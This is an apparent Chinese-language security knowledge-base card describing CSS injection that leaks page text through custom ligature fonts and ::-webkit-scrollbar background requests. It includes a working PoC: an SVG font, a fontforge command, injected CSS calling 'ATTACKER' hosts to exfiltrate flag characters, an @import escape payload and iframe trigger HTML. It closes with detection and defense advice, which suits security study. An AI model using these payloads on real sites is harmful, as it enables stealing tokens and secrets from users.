---
id: web-generic-xs-leaks-css-ligature-font-scrollbar-exfil
title: CSS 注入 + 自定义连字字体滚动条外带：零宽字形把候选串造成溢出，::-webkit-scrollbar 背景请求逐位爆破页面文本
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-ligature-font-scrollbar-exfil
tags:
- web
- xs-leaks
- css-injection
- font-ligature
- woff
- scrollbar
- exfiltration
- chrome
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V932
  verified_at: '2026-11-17T23:01:56+08:00'
  notes: 已对照原文全文及7张图片核对：SVG 零宽字体+超宽连字、fontforge 转 WOFF、::-webkit-scrollbar:horizontal 背景外带、窄 iframe 触发滚动条、@import %0a){} 逃逸、先大后小宽度防误判，payload 与原文一致（图03/06 回连带 flag 前缀）。dedup 仅 related（属性选择器/pattern:valid 等其它 CSS 外带卡），非同一条链；dup-scan 无涉及 pair。浏览器技巧类无 affected_versions。未实机复跑。
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-ligature-font-scrollbar-exfil/
draft: false
kb_aliases:
- 连字字体外带
- WOFF 连字侧信道
- 滚动条外带
- CSS 字体宽度 oracle
- fontforge 连字 WOFF
---

## 一句话结论

存在 CSS 注入且允许加载外部字体/图片时，可让攻击者服务器按“已知前缀 + 候选字符”动态生成 WOFF：所有可见字符宽度为 0，只有该候选串被定义成超宽连字；若页面文本中出现该串，连字生效把元素撑宽，在窄 iframe 里产生横向滚动条，`body::-webkit-scrollbar:horizontal { background:url(attacker) }` 只在滚动条出现时发起请求，攻击者凭回连即可逐位爆破 `<script>` 等标签内的文本（连 HTML 注入都不需要，纯 CSS 侧信道）。

## 原理

- **连字是字体层面的字形替换**：OpenType/SVG 字体可把多个字符序列映射成一个字形（如 `fi`→`ﬁ`），并可为该字形指定任意宽度；把候选串（前缀+一个字符）定义成 `horiz-adv-x=10000` 的连字、其余字符全部定义成 0 宽，页面只要包含该候选串，这段文字的总宽度就会暴涨。
- **宽度差转成可观测请求**：`::-webkit-scrollbar:horizontal` 伪元素的 `background` 只在出现横向滚动条时才会被加载；把背景设为攻击者 URL，滚动条出现即产生一次 GET，服务端日志就是布尔 oracle。
- **为什么要把页面关进窄 iframe**：正常页面宽度足够，内容撑宽不一定出滚动条；用固定小宽度的 iframe 引入目标页，字体导致的宽度溢出必然触发横向滚动条；再配合 `body{overflow-x:auto;white-space:nowrap}` 禁止换行、保证横向溢出。
- **为什么要先放大再缩小 iframe**：iframe 加载时 `<script>` 内容可能先被解析并短暂撑出滚动条（字体尚未加载完），造成误判；先把 iframe 宽度设为很大（如 100000px）避免提前出滚动条，`onload` 后再把宽度改为 10~100px，此时仍溢出就一定是连字造成的。
- **如何对 `<script>` 里的 token 生效**：`<script>` 默认 `display:none` 不参与渲染；注入 `script{display:table;font-family:"hack";white-space:nowrap}` 强制渲染脚本内容，即可对其施加连字字体。原文用 `*{display:none} html,body{display:block} script{display:block}` 只保留目标元素，避免其它文本干扰。
- **CSS 注入点位于 @import 内时的突破**：输入被拼进 `@import url("/static/css/${css}/bootstrap.min.css");` 时，用换行 `%0a` 让 URL 字符串非法、以 `){}` 闭合并结束规则，随后即可写任意 CSS；末尾残余因 CSS 错误恢复被忽略（也可用 `/*...*/` 注释包裹）。
- **成立条件**：CSP 允许 `font-src` 与 `img-src`（或 `style-src` 下可加载外部字体）指向攻击者；浏览器支持 `::-webkit-scrollbar` 伪元素（Chromium/WebKit；Firefox 不支持）；注入点可反复加载（每次换候选字符）。

## 触发条件

- 目标页面存在 CSS 注入（可注入 `<style>`/样式表内容），或输入落入 CSS 上下文可被闭合逃逸。
- 待泄露文本位于可被 CSS 选择器样式化的元素中（含可强制显示为块的 `<script>` 标签）。
- CSP 允许攻击者域名作为字体与背景图片来源；受害者使用 Chromium/WebKit 内核。
- 攻击者能运行 fontforge（SVG→WOFF）与按前缀动态出字体的 HTTP 服务，并可观察回连日志。

## 利用步骤

1. 构造 SVG 字体：为 0x20–0x7e 每个可见字符生成 0 宽 glyph，再把“前缀+候选字符”定义为宽度 10000 的连字；用 fontforge 转成 WOFF（`Generate($1:r + ".woff")`）。
2. 起两个服务：`/font/:prefix/:chars` 动态生成并返回 WOFF；另一个端口接收 `::-webkit-scrollbar` 背景请求，日志即回连。
3. 构造注入 CSS：用 `%0a){}` 逃逸 `@import`，注入 `@font-face` 指向字体服务、`script{display:block;font-family:...}`、`body/html` 显示与 `overflow-x:auto;white-space:nowrap`、`*{display:none}` 隐藏其它元素、`body::-webkit-scrollbar:horizontal{background:url(回连?前缀+候选)}`。
4. 外层页面用 iframe 加载带注入 CSS 的目标页：初始宽度 100000px，`onload` 后改为 100px，触发稳定滚动条判定。
5. 对每位字符遍历候选集并发起 iframe 加载，观察回连 URL 中的前缀+字符，命中的即下一位；更新前缀重复，直到拼出完整 token。

## PoC

字体定义（宽度 0 的可见字符 + 超宽连字）：

```xml
<svg><defs><font id="hack" horiz-adv-x="0">
  <font-face font-family="hack" units-per-em="1000"/><missing-glyph/>
  <glyph unicode="a" horiz-adv-x="0" d="M1 0z"/>
  <!-- ... 0x20-0x7e 全部 0 宽 ... -->
  <glyph unicode="hack" horiz-adv-x="9000" d="M1 0z"/>
</font></defs></svg>
```

```bash
# script.fontforge: Open($1); Generate($1:r + ".woff");
fontforge ./script.fontforge test.svg
```

注入 CSS（原文思路）：

```css
@font-face { font-family:"hack"; src:url("http://ATTACKER:9999/font/flag%7b/d"); }
html, body { display:block; }
* { display:none; }
body { overflow-y:hidden; overflow-x:auto; white-space:nowrap; }
body::-webkit-scrollbar { display:block; background:blue; }
body::-webkit-scrollbar:horizontal { display:block; background:blue url("http://ATTACKER:8888/?flag{d"); }
script { display:block; font-family:"hack"; white-space:nowrap; }
```

iframe 触发（原文自动化思路：先大后小，避免提前出滚动条）：

```html
<!-- theme 参数为 URL 编码后的 "%0a){}" + 上面注入的 CSS 规则 -->
<iframe scrolling="yes" src="http://TARGET/account/userinfo?theme=%0A)%7B%7D<URL编码的CSS>"
        style="width:1000000px" onload="event.target.style.width='100px'"></iframe>
```

命中时攻击者 8888 端口收到 `GET /?flag%7Bdobra_robota...`，未命中则无请求；逐位扩展前缀即还原 `<script>` 中的完整 token。

## 变体与关联

- 变体：连字宽度可用任意大值（原文 9000/10000），滚动条也可换成其它“宽度变化才触发”的 CSS 特性（如元素超出容器后加载背景、`:target` 配合 position 等）。
- 变体：不用字体，也可用 `text-indent`/`letter-spacing` 叠加配合 `:has` 做宽度 oracle，但可匹配的字符集与精度通常不如连字。
- 关联：属性值提取场景见 [[web-generic-xs-leaks-css-attribute-selector-exfil]]（`[value^=...]` 选择器 + 背景请求）；无外部资源时用 [[web-generic-xs-leaks-css-pattern-valid-frame-counting-token]]（pattern:valid + 帧计数）；XSS 外带多通道见 [[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]。
- 边界：Firefox 不支持 `::-webkit-scrollbar`；CSP 严格限制 `font-src`/`img-src` 时字体或回连被阻断；页面文本被拆分到多个元素/多次渲染时需调整选择器；每次只能测一个候选，字符集大时请求量高。

## 检测与防御

- 检测：HTML/CSS 中出现动态 `@font-face` 指向陌生域名、`::-webkit-scrollbar` 背景 URL、`script{display:block}`、`*{display:none}` 组合；短时间大量针对同一页面的 iframe 加载且携带不同 `theme`/样式参数；异常 WOFF 请求与回连同源关联。
- 防御：对用户输入做 CSS 上下文转义，禁止 CSS 注入（把用户值限制为枚举/十六进制颜色等强类型）；`style-src` 禁止内联与外部样式，`font-src`/`img-src` 白名单化。
- 加固：敏感 token 不直接渲染进 DOM 文本（尤其不要放进可被 CSS 样式化的元素/脚本块）；CSP 加 `Trusted Types`；监控页面被大量 iframe 引用与异常字体加载。
